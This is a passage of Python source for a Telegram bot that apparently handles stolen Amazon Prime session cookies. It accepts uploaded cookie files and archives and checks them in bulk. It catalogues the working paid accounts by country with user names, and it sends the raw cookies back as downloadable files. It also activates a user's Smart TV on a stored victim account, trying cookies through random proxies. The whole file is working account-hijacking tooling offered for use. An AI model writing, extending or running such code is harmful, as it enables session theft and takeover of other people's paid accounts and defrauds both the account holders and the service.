    pool = list(paid_rows)
    random.shuffle(pool)

    for row in pool:
        jar = parse_netscape_cookies(row["raw_cookie"])
        proxy = random.choice(proxies) if proxies else None
        res = await loop.run_in_executor(None, pair_smart_tv_sync, jar, code, proxy)
        if res.get("success"):
            await msg.edit_text(
                f"<b>TV ACTIVATED</b>\n"
                f"• Code: <code>{code}</code>\n"
                f"• Account: #{row['id']} <code>{row['user_name']}</code> ({row['country']})\n"
                f"• Device: <code>{res.get('device', 'Smart TV')}</code>",
                parse_mode=ParseMode.HTML,
            )
            return

    await msg.edit_text(f"Failed to activate <code>{code}</code> with stored paid accounts.", parse_mode=ParseMode.HTML)


async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_authorized(update):
        return
    doc: Optional[Document] = update.message.document
    if not doc:
        return
    fname = doc.file_name or "upload.txt"
    ext = Path(fname).suffix.lower()
    if ext not in (COOKIE_EXTS | {".zip", ".rar"}):
        await update.message.reply_text("Send .txt, .cookie, .json, .zip, or .rar.")
        return

    upload_path = COOKIES_DIR / f"{int(time.time())}_{sanitize(fname)}"
    tg_file = await doc.get_file()
    await tg_file.download_to_drive(custom_path=str(upload_path))

    status_msg = await update.message.reply_text(
        f"Queued <code>{fname}</code> for 1-by-1 threaded check...",
        parse_mode=ParseMode.HTML,
    )

    files_to_check: List[Path] = []
    if ext in {".zip", ".rar"}:
        work_dir = EXTRACT_DIR / f"job_{int(time.time())}_{upload_path.stem}"
        try:
            files_to_check = extract_archive_to_dir(upload_path, work_dir)
        except Exception as ex:
            await status_msg.edit_text(f"Archive extract error: <code>{ex}</code>", parse_mode=ParseMode.HTML)
            return
    else:
        files_to_check = [upload_path]

    if not files_to_check:
        await status_msg.edit_text("No cookie files found inside upload.")
        return

    queue: ThreadedCheckerQueue = context.bot_data["queue"]
    job = CheckJob(chat_id=update.effective_chat.id, message_id=status_msg.message_id, files=files_to_check)
    await queue.enqueue(job)


async def handle_callback(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    query: Optional[CallbackQuery] = update.callback_query
    if not query or not query.data:
        return
    await query.answer()
    store: PrimeStore = context.bot_data["store"]
    parts = query.data.split(":")
    action = parts[0]

    if action == "ctypg":
        page = int(parts[1])
        countries = store.list_countries()
        await query.edit_message_text(
            "<b>Select Country (Paid Only):</b>",
            reply_markup=build_country_keyboard(countries, page),
            parse_mode=ParseMode.HTML,
        )
    elif action == "cty":
        country = parts[1]
        page = int(parts[2])
        rows_data = store.list_accounts_by_country(country)
        await query.edit_message_text(
            f"<b>Paid Accounts — {TRANSLATE.get(country, country)} ({country})</b>",
            reply_markup=build_account_list_keyboard(country, rows_data, page),
            parse_mode=ParseMode.HTML,
        )
    elif action == "acc":
        acc_id = int(parts[1])
        country = parts[2]
        page = int(parts[3])
        row = store.get_account(acc_id)
        if not row:
            await query.edit_message_text("Account not found.")
            return
        await query.edit_message_text(
            format_account_details(row),
            reply_markup=build_account_detail_keyboard(acc_id, country, page),
            parse_mode=ParseMode.HTML,
        )
    elif action == "accnext":
        acc_id = int(parts[1])
        country = parts[2]
        page = int(parts[3])
        rows_data = store.list_accounts_by_country(country)
        ids = [int(r["id"]) for r in rows_data]
        next_id = ids[(ids.index(acc_id) + 1) % len(ids)] if acc_id in ids and ids else acc_id
        row = store.get_account(next_id)
        if row:
            await query.edit_message_text(
                format_account_details(row),
                reply_markup=build_account_detail_keyboard(next_id, country, page),
                parse_mode=ParseMode.HTML,
            )
    elif action == "ck":
        acc_id = int(parts[1])
        row = store.get_account(acc_id)
        if not row:
            return
        with tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False, encoding="utf-8") as tf:
            tf.write(row["raw_cookie"])
            tmp_path = tf.name
        try:
            await query.message.reply_document(
                document=open(tmp_path, "rb"),
                filename=f"{sanitize(row['user_name'])}-{row['country']}-PAID.txt",
                caption=f"Output cookie for #{row['id']} ({row['user_name']})",
            )
        finally:
            Path(tmp_path).unlink(missing_ok=True)
    elif action == "tvask":
        acc_id = int(parts[1])
        await query.message.reply_text(
            f"Run <code>/primetv YOURCODE</code> to pair using paid pool (account #{acc_id} selected).",
            parse_mode=ParseMode.HTML,
        )


async def post_init(application: Application) -> None:
    ensure_dirs()
    store = PrimeStore(DB_PATH)
    queue = ThreadedCheckerQueue(store, max_workers=WORKER_THREADS)
    queue.app = application  # type: ignore[attr-defined]
    queue.start()
    application.bot_data["store"] = store
    application.bot_data["queue"] = queue

    # Automatically register bot commands on startup + record initial Singapore ping.
    await application.bot.set_my_commands(BOT_COMMANDS)
    loop = asyncio.get_running_loop()
    await loop.run_in_executor(None, measure_singapore_ping_sync, store)


def main() -> None:
    if not BOT_TOKEN:
        raise RuntimeError("BOT_TOKEN is required.")
    app = Application.builder().token(BOT_TOKEN).post_init(post_init).build()
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("ping", cmd_ping))
    app.add_handler(CommandHandler("accounts", cmd_accounts))
    app.add_handler(CommandHandler("clearfree", cmd_clearfree))
    app.add_handler(CommandHandler("primetv", cmd_primetv))
    app.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    app.add_handler(CallbackQueryHandler(handle_callback))
    app.run_polling(drop_pending_updates=True)


if __name__ == "__main__":
    main()
